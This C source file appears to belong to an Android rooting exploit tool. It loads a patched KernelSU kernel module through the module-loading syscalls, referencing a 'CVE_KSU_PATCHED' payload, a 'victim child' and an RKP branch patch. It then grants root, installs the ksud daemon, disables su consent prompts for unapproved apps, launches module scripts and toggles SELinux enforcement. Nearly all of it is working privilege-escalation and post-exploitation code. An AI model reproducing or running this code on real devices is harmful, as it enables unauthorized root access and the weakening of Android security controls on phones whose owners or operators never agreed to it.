/* The manager ksud's `late-load` daemonizes before it runs the module stages and only
 * force-stops/restarts the manager after every stage finishes.  Watching the
 * manager pid is therefore a reliable completion signal: until it changes (or
 * appears, if the manager was not running), late-load is still applying module
 * scripts.  Waiting here prevents the auto soft reboot from racing late-load,
 * which otherwise leaves modules half-applied until a second soft reboot. */
static int manager_pid(void)
{
    char out[128], cmd[192], *p, *e;
    char *av[] = { (char *)"/system/bin/sh", (char *)"-c", cmd, NULL };
    long v;

    if (!g_manager_pkg[0])
        return -1;
    /* Do not go through su here: late-load force-stops/restarts the manager,
     * and a su request issued in that window can sit waiting for the manager
     * that is exactly what we are waiting on.  pidof itself needs no root. */
    snprintf(cmd, sizeof(cmd), "pidof '%s' 2>/dev/null", g_manager_pkg);
    if (run_argv(av, out, sizeof(out), 5000) != 0)
        return -1;
    for (p = out; *p && (*p < '0' || *p > '9'); p++)
        ;
    if (!*p)
        return -1;
    v = strtol(p, &e, 10);
    if (e == p || v <= 0 || v >= 0x7fffffffL)
        return -1;
    return (int)v;
}

static int su_root_ready(void)
{
    char out[128], *e;
    long v;

    out[0] = 0;
    if (su_cmd("id -u", out, sizeof(out)) != 0)
        return 0;
    v = strtol(out, &e, 10);
    return e != out && v == 0;
}

static void wait_late_load_complete(int before)
{
    int now = -1, changed = 0;

    printf("[ksu] waiting for late-load completion (manager pid=%d)\n", before);
    for (int i = 0; i < 240; i++) {
        now = manager_pid();
        if (!changed && now > 0 && (before <= 0 || now != before)) {
            changed = 1;
            printf("[ksu] manager restarted: pid %d -> %d; waiting for su\n",
                   before, now);
        }
        if (changed && (i % 4 == 0) && su_root_ready()) {
            printf("[ksu] late-load complete: manager pid %d -> %d\n", before,
                   now);
            return;
        }
        if (i && i % 20 == 0)
            printf("[ksu] late-load: still waiting (manager pid=%d)\n", now);
        usleep(250000);
    }
    printf("[ksu] late-load completion not observed (manager pid=%d); continuing anyway\n",
           now);
}

/* stage_install() runs once in the root child and again in the parent.  Without
 * a marker the late-load path runs twice, which doubles the wait and can make
 * modules look like they need two soft reboots.  Key the marker by boot_id so a
 * later boot always re-stages, while a second call in the same boot is a no-op. */
static int stage_marker(char *buf, size_t cap)
{
    char boot[64] = "";
    FILE *f = fopen("/proc/sys/kernel/random/boot_id", "r");
    size_t n;

    if (!f)
        return -1;
    n = fread(boot, 1, sizeof(boot) - 1, f);
    fclose(f);
    while (n && (boot[n - 1] == '\n' || boot[n - 1] == '\r'))
        boot[--n] = 0;
    if (!boot[0])
        return -1;
    snprintf(buf, cap, "/data/local/tmp/99491-stage-%s", boot);
    return 0;
}

/* Put the user's saved feature config back if stage_install replaced it. */
static int restore_feature_snapshot(void)
{
    char out[512];

    return stage_cmd("if [ -f /data/adb/ksu/.feature_config.1root.bak ]; then "
                     "cp -f /data/adb/ksu/.feature_config.1root.bak /data/adb/ksu/.feature_config && "
                     "rm -f /data/adb/ksu/.feature_config.1root.bak || exit 1; "
                     "/data/adb/ksud feature load >/dev/null 2>&1 || exit 2; fi",
                     out, sizeof(out), 15000);
}

/* Success path: restore the saved shell policy for next boot, persist
 * su_request=0 so unapproved apps are denied silently (no prompt), and leave
 * shell su open in runtime for this app-launched boot. */
static int finalize_feature_config(void)
{
    char out[512];
    int rc = restore_feature_snapshot();

    if (rc != 0)
        printf("[ksu] feature snapshot restore rc=%d; keeping current feature state\n", rc);
    return stage_cmd("/data/adb/ksud feature set su_request 0 >/dev/null 2>&1; "
                     "/data/adb/ksud feature save >/dev/null 2>&1; "
                     "/data/adb/ksud feature set shell_su_adb_only 0 >/dev/null 2>&1",
                     out, sizeof(out), 15000);
}

static int stage_install(void)
{
    char out[2048], cmd[1200], marker[128];
    int have_marker = stage_marker(marker, sizeof(marker)) == 0;
    int rc;

    if (have_marker && access(marker, F_OK) == 0) {
        printf("[ksu] stage already applied this boot; skipping duplicate setup\n");
        return 0;
    }
    ensure_ksud_path();
    snprintf(cmd, sizeof(cmd),
             "mkdir -p /data/adb/ksu/bin /data/adb/modules && "
             "cp -f %s /data/adb/ksud && chmod 755 /data/adb/ksud",
             g_ksud);
    rc = stage_cmd(cmd, out, sizeof(out), 15000);
    printf("[ksu] stage cp rc=%d: %s\n", rc, out);
    if (rc != 0)
        return -1;
    rc = stage_cmd("/data/adb/ksud install", out, sizeof(out), 30000);
    printf("[ksu] ksud install rc=%d: %s\n", rc, out);
    if (rc != 0)
        return -1;
    (void)stage_cmd("ln -sf /data/adb/ksud /data/adb/ksu/bin/su && "
                    "ln -sf /data/adb/ksud /data/adb/ksu/bin/ksud",
                    out, sizeof(out), 10000);

    /* The kernel module is already live, so ksud late-load skips
     * loading its own (possibly mismatched) ko and instead runs the full
     * late-load userspace path. That path installs ksud assets, applies stage
     * scripts, and reapplies the saved feature config. Back up the user's
     * config once, disable unapproved-app prompts (su_request 0: same silent
     * deny as KernelSU-Next without its request gate), and keep shell su
     * usable for this app-launched session. */
    rc = stage_cmd("if [ ! -f /data/adb/ksu/.feature_config.1root.bak ] && "
                   "[ -f /data/adb/ksu/.feature_config ]; then "
                   "cp -f /data/adb/ksu/.feature_config /data/adb/ksu/.feature_config.1root.bak || exit 1; fi; "
                   "/data/adb/ksud feature set shell_su_adb_only 0 >/dev/null 2>&1 || exit 2; "
                   "/data/adb/ksud feature set su_request 0 >/dev/null 2>&1 || exit 3; "
                   "/data/adb/ksud feature save >/dev/null 2>&1 || exit 4",
                   out, sizeof(out), 15000);
    printf("[ksu] temporary feature policy rc=%d\n", rc);
    if (rc != 0) {
        (void)restore_feature_snapshot();
        printf("[-] cannot set temporary OneSU feature policy; refusing incomplete setup\n");
        return -1;
    }
    int late_ok = 0;
    if (g_manager_pkg[0]) {
        int before = manager_pid();

        snprintf(cmd, sizeof(cmd),
                 "/data/adb/ksud late-load --allow-shell --package-name '%s'",
                 g_manager_pkg);
        rc = stage_cmd(cmd, out, sizeof(out), 45000);
        printf("[ksu] ksud late-load rc=%d: %s\n", rc, out);
        late_ok = rc == 0;
        if (late_ok)
            wait_late_load_complete(before);
    }

    (void)stage_cmd("/data/adb/ksud feature set su_compat 1; "
                    "/data/adb/ksud feature set su_request 0; "
                    "/data/adb/ksud feature set sulog 1; "
                    "/data/adb/ksud feature set shell_su_adb_only 0; "
                    "/data/adb/ksud feature set zygisk 1 2>/dev/null; "
                    "/data/adb/ksud feature set zygisk_next 1 2>/dev/null",
                    out, sizeof(out), 15000);

    /* Apply module/userspace stages now. late-load should handle this, but on
     * some LKM setups modules still don't activate until a soft reboot.
     * Running these explicitly (best-effort) makes active modules take effect
     * in the current session when the kernel supports it. */
    rc = stage_cmd("/data/adb/ksud post-fs-data", out, sizeof(out), 60000);
    printf("[ksu] ksud post-fs-data rc=%d\n", rc);
    rc = stage_cmd("/data/adb/ksud services", out, sizeof(out), 30000);
    printf("[ksu] ksud services rc=%d: %s\n", rc, out);
    rc = stage_cmd("/data/adb/ksud boot-completed", out, sizeof(out), 30000);
    printf("[ksu] ksud boot-completed rc=%d: %s\n", rc, out);
    (void)stage_cmd("/data/adb/ksud module update 2>/dev/null; "
                    "/data/adb/ksud module mount 2>/dev/null; "
                    "/data/adb/ksud metamodule mount 2>/dev/null",
                    out, sizeof(out), 30000);
    /* Try to start enabled module service scripts for live activation. */
    (void)stage_cmd("for d in /data/adb/modules/*; do "
                    "[ -d \"$d\" ] || continue; "
                    "[ -f \"$d/disable\" ] && continue; "
                    "[ -f \"$d/remove\" ] && continue; "
                    "if [ -f \"$d/service.sh\" ]; then "
                    "sh \"$d/service.sh\" >/dev/null 2>&1 & fi; "
                    "done",
                    out, sizeof(out), 15000);
    if (!late_ok) {
        (void)stage_cmd("nohup /data/adb/ksud sudaemon >/dev/null 2>&1 &",
                        out, sizeof(out), 10000);
    }
    (void)stage_cmd("/data/adb/ksud debug mark refresh", out, sizeof(out),
                    10000);

    /* late-load restarts the manager itself. Only force-stop here when the
     * fallback path was used so the manager still re-reads fresh state. */
    if (!late_ok && g_manager_pkg[0]) {
        snprintf(cmd, sizeof(cmd), "am force-stop %s", g_manager_pkg);
        (void)stage_cmd(cmd, out, sizeof(out), 10000);
    }
    if (have_marker) {
        snprintf(cmd, sizeof(cmd), "touch '%s'", marker);
        (void)stage_cmd(cmd, out, sizeof(out), 5000);
    }
    return 0;
}

/* Read the kernel ring buffer through the syslog syscall and keep it next to
 * the payload.  Runs in the capped child right after finit_module(), before
 * su is checked, so a failed module bring-up still leaves its dmesg behind. */
static void ksu_dump_kmsg(const char *tag)
{
    unsigned char *buf;
    long n;
    char dir[512], path[700];
    int f;

    buf = malloc(1 << 20);
    if (!buf)
        return;
    errno = 0;
    n = syscall(116 /* __NR_syslog */, 3 /* READ_ALL */, buf, 1 << 20);
    if (self_dir(dir, sizeof(dir)) != 0)
        snprintf(dir, sizeof(dir), "/data/local/tmp");
    snprintf(path, sizeof(path), "%s/kmsg_%s.txt", dir, tag);
    f = open(path, O_WRONLY | O_CREAT | O_TRUNC, 0644);
    if (f >= 0) {
            if (n > 0) {
            long i;

            for (i = 0; i + 11 <= n; i++) {
                if (!memcmp(buf + i, "128MB range", 11)) {
                    g_bad_dispatch = 1;
                    break;
                }
            }
            (void)write(f, buf, (size_t)n);
        } else {
            char m[128];
            int l = snprintf(m, sizeof(m), "syslog n=%ld errno=%d\n", n, errno);

            (void)write(f, m, (size_t)l);
        }
        close(f);
    }
    free(buf);
}

int ksu_load_module_child(void)
{
    const char *path = getenv("CVE_KSU_PATCHED");
    unsigned char *img = NULL;
    ssize_t n;
    int fd, err;
    long rc;

    if (!path || !*path) {
        printf("[-] CVE_KSU_PATCHED missing\n");
        return -1;
    }
    fd = open(path, O_RDONLY | O_CLOEXEC);
    if (fd < 0) {
        printf("[-] open %s failed errno=%d\n", path, errno);
        return -1;
    }
    errno = 0;
    rc = syscall(SYS_finit_module, fd, "allow_shell=1", 0);
    err = errno;
    close(fd);
    printf("[ksu] finit_module rc=%ld errno=%d\n", rc, err);
    if (rc != 0) {
        struct stat st;
        int f = open(path, O_RDONLY | O_CLOEXEC);

        if (f >= 0 && fstat(f, &st) == 0 && st.st_size > 0) {
            img = malloc((size_t)st.st_size);
            if (img) {
                size_t used = 0;

                while (used < (size_t)st.st_size &&
                       (n = read(f, img + used, (size_t)st.st_size - used)) > 0)
                    used += (size_t)n;
                if (used == (size_t)st.st_size) {
                    errno = 0;
                    rc = syscall(SYS_init_module, img, used,
                                 "allow_shell=1");
                    printf("[ksu] init_module rc=%ld errno=%d\n", rc, errno);
                }
                free(img);
            }
        }
        if (f >= 0)
            close(f);
    }
    if (rc != 0)
        return -1;

    ksu_dump_kmsg("load");

    if (grant_root() == 0 && geteuid() == 0) {
        int sr = stage_install();

        printf("[ksu] child stage rc=%d\n", sr);
    } else {
        printf("[ksu] child GRANT_ROOT skipped (uid=%d euid=%d); parent will continue via su/module path\n",
               (int)getuid(), (int)geteuid());
    }
    return 0;
}

/* The child dumps the kernel log right after finit_module(); the parent
 * re-reads that file to learn whether the RKP branch patch failed (module
 * out of +-128MB branch range) instead of waiting 30s on a dead su. */
static int kmsg_bad(void)
{
    char dir[512], path[700];
    unsigned char *buf;
    int f;
    ssize_t n;
    long i;

    if (self_dir(dir, sizeof(dir)) != 0)
        snprintf(dir, sizeof(dir), "/data/local/tmp");
    snprintf(path, sizeof(path), "%s/kmsg_load.txt", dir);
    f = open(path, O_RDONLY | O_CLOEXEC);
    if (f < 0)
        return 0;
    buf = malloc(1 << 20);
    if (!buf) {
        close(f);
        return 0;
    }
    n = read(f, buf, 1 << 20);
    close(f);
    if (n <= 0) {
        free(buf);
        return 0;
    }
    for (i = 0; i + 11 <= n; i++) {
        if (!memcmp(buf + i, "128MB range", 11)) {
            free(buf);
            return 1;
        }
    }
    free(buf);
    return 0;
}

/* --------------------------------------------------------- parent finish */

int ksu_finish(void)
{
    long dl = now_ms() + 20000L;
    char out[512];
    int ok = 0, restore_rc;

    while (now_ms() < dl && !module_live())
        usleep(100000);
    if (!module_live()) {
        printf("[-] kernelsu module not live\n");
        return -1;
    }
    printf("[ksu] module live\n");

    /* The victim child runs GRANT_ROOT and stages ksud itself, possibly
     * after the capcheck result reached us.  Give it time to finish before
     * falling back to our own (non-root) creds. */
    dl = now_ms() + 30000L;
    while (now_ms() < dl) {
        if (kmsg_bad()) {
            g_bad_dispatch = 1;
            break;
        }
        out[0] = 0;
        if (su_cmd("id", out, sizeof(out)) == 0 &&
            strstr(out, "u:r:ksu:s0")) {
            printf("[ksu] su usable: %s\n", out);
            g_su_ok = 1;
            break;
        }
        usleep(250000);
    }

    if (g_bad_dispatch) {
        printf("[-] BAD BOOT: KernelSU dispatcher out of the +-128MB branch range\n");
        printf("[-] the module landed too far from kernel text; RKP branch patch failed\n");
        printf("[-] su cannot come up on this boot: REBOOT the phone and run again\n");
        return -1;
    }

    if (!g_su_ok) {
        int st = grant_root();

        if (st != 0 || geteuid() != 0) {
            printf("[-] GRANT_ROOT failed and su is not usable\n");
            return -1;
        }
        printf("[ksu] parent GRANT_ROOT ok\n");
    }

    /* Always install/configure ksud for this module, even when su already
     * works from an earlier KSU install.  Otherwise the manager stays in
     * "jailbreak mode" with empty Superuser/Modules lists because nothing
     * ever created /data/adb/ksu or registered the manager with ksud. */
    if (stage_install() != 0) {
        printf("[-] stage install failed\n");
        (void)restore_feature_snapshot();
        return -1;
    }

    for (int i = 0; i < 60 && !ok; i++) {
        out[0] = 0;
        if (su_cmd("id -u", out, sizeof(out)) == 0) {
            char *e;
            long v = strtol(out, &e, 10);

            if (e != out && v == 0)
                ok = 1;
        }
        if (!ok)
            usleep(250000);
    }
    if (!ok) {
        printf("[-] su root check failed\n");
        (void)restore_feature_snapshot();
        return -1;
    }
    printf("[ksu] su -c id -u = 0\n");
    (void)stage_cmd("echo 1 > /sys/fs/selinux/enforce", out, sizeof(out),
                    10000);
    printf("[ksu] selinux enforcing restored\n");
    restore_rc = finalize_feature_config();
    printf("[ksu] unknown-app su requests disabled; feature config rc=%d\n", restore_rc);
    printf("ROOT DONE\n");
    fflush(stdout);
    return 0;
}
